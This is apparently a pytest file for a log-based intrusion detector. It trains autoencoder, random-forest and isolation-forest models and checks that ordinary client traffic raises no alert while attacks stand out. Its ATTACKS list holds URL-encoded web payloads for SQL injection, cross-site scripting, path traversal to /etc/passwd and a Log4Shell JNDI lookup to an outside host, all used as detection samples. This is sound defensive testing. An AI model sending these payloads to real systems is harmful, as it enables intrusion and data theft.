"""
©AngelaMos | 2026
test_trained_models.py

Judges trained models by traffic the training data generator
did not write

Trains all three models once on generated data, then sends log
lines through the real pipeline on fakeredis: the bundled
sample log, and sixty requests from each of five ordinary
clients that differ from each other as much as real ones do (a
visitor, a health check, an API client, a busy proxy, a
download). Ordinary requests must neither look anomalous to
the autoencoder nor raise an alert, and attacks must stand out
for the autoencoder and for the random forest. The isolation
forest has to notice a client that behaves like no other

Connects to:
  ml/orchestrator         - TrainingOrchestrator
  ml/synthetic            - generate_mixed_dataset
  core/detection          - InferenceEngine, RuleEngine
  core/ingestion/pipeline - Pipeline
"""

import random
from collections.abc import Iterator
from datetime import UTC, datetime, timedelta
from pathlib import Path

import fakeredis.aioredis
import numpy as np
import pytest
import torch

from app.config import settings
from app.core.detection.ensemble import classify_severity
from app.core.detection.inference import InferenceEngine
from app.core.detection.rules import RuleEngine
from app.core.ingestion.pipeline import Pipeline, ScoredRequest
from ml.orchestrator import TrainingOrchestrator
from ml.synthetic import generate_mixed_dataset


SAMPLE_LOG = Path(__file__).parents[2] / "data/sample-logs/sample-access.log"

BROWSER = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/18.2 Mobile/15E148 Safari/604.1"
)

ORDINARY_CLIENTS: dict[
    str,
    tuple[str,
          str,
          float,
          list[tuple[str,
                     int]]]
] = {
    "visitor": (
        "203.0.113.20",
        BROWSER,
        4,
        [
            ("/",
             18_400),
            ("/assets/index-9f3a1c.js",
             142_000),
            ("/search?q=men%27s+boots+size+10",
             9_800),
            ("/products/trail-runner-2"
             "?variant=4410",
             22_100),
        ]
    ),
    "health check": ("10.0.3.7",
                     "kube-probe/1.31",
                     10,
                     [("/healthz",
                       2)]),
    "API client": (
        "198.51.100.8",
        "python-requests/2.32.3",
        30,
        [
            (
                "/api/v2/orders?limit=100&updated"
                "_since=2026-12-01T00%3A00%3A00Z",
                51_000
            )
        ]
    ),
    "busy proxy":
    ("172.20.0.1",
     BROWSER,
     0.05,
     [("/index.html",
       3_200),
      ("/api/v1/users/42",
       310)]),
    "download": ("192.0.2.77",
                 BROWSER,
                 60,
                 [("/files/manual.pdf",
                   9_400_000)]),
}

ATTACKS = [
    "/products?id=1%27%20OR%201%3D1--",
    "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "/static/..%2F..%2F..%2Fetc%2Fpasswd",
    "/?x=%24%7Bjndi%3Aldap%3A%2F%2F198.51.100.66%2Fa%7D",
]


def _log_line(ip: str, time: datetime, uri: str, size: int, user_agent: str) -> str:
    """
    A successful GET request in the combined log format
    """
    return (
        f"{ip} - - [{time:%d/%b/%Y:%H:%M:%S %z}] "
        f'"GET {uri} HTTP/1.1" 200 {size} "-" "{user_agent}"'
    )


def _ordinary_lines(name: str) -> list[str]:
    """
    Sixty requests of one client, starting at noon on a Monday
    """
    ip, user_agent, gap, pages = ORDINARY_CLIENTS[name]
    start = datetime(2026, 12, 21, 12, tzinfo = UTC)
    return [
        _log_line(
            ip,
            start + timedelta(seconds = int(i * gap)),
            *pages[i % len(pages)],
            user_agent
        ) for i in range(60)
    ]


@pytest.fixture(scope = "module")
def engine(
    tmp_path_factory: pytest.TempPathFactory,
    mlflow_uri: str,
) -> Iterator[InferenceEngine]:
    """
    Models trained the way a first start of the stack trains them
    """
    workdir = tmp_path_factory.mktemp("trained")
    random.seed(7)
    np.random.seed(7)
    torch.manual_seed(7)
    X, y = generate_mixed_dataset(2000, 1000)
    with pytest.MonkeyPatch.context() as patch:
        patch.chdir(workdir)
        patch.setattr(settings, "mlflow_tracking_uri", mlflow_uri)
        result = TrainingOrchestrator(output_dir = workdir / "models").run(X, y)
        assert result.passed_gates
        yield InferenceEngine(str(workdir / "models"))


async def _score(lines: list[str], engine: InferenceEngine) -> list[ScoredRequest]:
    """
    Results of the running pipeline for log lines
    """
    results: list[ScoredRequest] = []

    async def collect(scored: ScoredRequest) -> None:
        results.append(scored)

    pipeline = Pipeline(
        redis_client = fakeredis.aioredis.FakeRedis(decode_responses = True),
        rule_engine = RuleEngine(),
        inference_engine = engine,
        on_result = collect,
    )
    await pipeline.start()
    for line in lines:
        await pipeline.raw_queue.put(line)
    await pipeline.stop()
    return results


@pytest.mark.parametrize("client", ORDINARY_CLIENTS)
async def test_ordinary_client_raises_no_alert(
    engine: InferenceEngine,
    client: str
) -> None:
    """
    No request of an ordinary client is anomalous or above LOW
    """
    results = await _score(_ordinary_lines(client), engine)
    assert len(results) == 60
    assert max(scored.ml_scores["ae"] for scored in results) < 0.9
    assert {classify_severity(scored.final_score) for scored in results} == {"LOW"}


async def test_sample_log_alerts_on_the_attacks_only(engine: InferenceEngine) -> None:
    """
    In the bundled log, only the requests a rule matches raise an alert
    """
    results = await _score(SAMPLE_LOG.read_text().splitlines(), engine)
    assert len(results) == 50
    for scored in results:
        alert = classify_severity(scored.final_score) != "LOW"
        assert alert == bool(scored.rule_result.matched_rules), scored.entry.raw_line
        assert alert or scored.ml_scores["ae"] < 0.9


@pytest.mark.parametrize("model", ["ae", "rf"])
async def test_attacks_stand_out(engine: InferenceEngine, model: str) -> None:
    """
    The autoencoder and the random forest rate every attack above every
    ordinary request
    """
    noon = datetime(2026, 12, 21, 12, tzinfo = UTC)
    attacks = await _score(
        [
            _log_line(f"203.0.113.{i + 1}",
                      noon,
                      uri,
                      4_000,
                      BROWSER) for i, uri in enumerate(ATTACKS)
        ],
        engine,
    )
    ordinary = await _score(
        [line for client in ORDINARY_CLIENTS for line in _ordinary_lines(client)],
        engine,
    )
    lowest_attack = min(scored.ml_scores[model] for scored in attacks)
    assert lowest_attack > max(scored.ml_scores[model] for scored in ordinary)


async def test_isolation_forest_notices_an_unusual_client(
    engine: InferenceEngine,
) -> None:
    """
    It does not see the payload of a single request. A client that is far
    from ordinary in many ways gets a higher score than any other
    """
    noon = datetime(2026, 12, 21, 12, tzinfo = UTC)
    crawler = await _score(
        [
            _log_line(
                "203.0.113.9",
                noon + timedelta(seconds = i // 20),
                f"/{'a/' * 40}{i}/{'x' * 600}?{'p=1&' * 60}",
                80_000_000,
                "x" * 700,
            ) for i in range(1200)
        ],
        engine,
    )
    ordinary = await _score(
        [line for client in ORDINARY_CLIENTS for line in _ordinary_lines(client)],
        engine,
    )
    lowest = min(scored.ml_scores["if"] for scored in crawler[-100 :])
    assert lowest > max(scored.ml_scores["if"] for scored in ordinary)
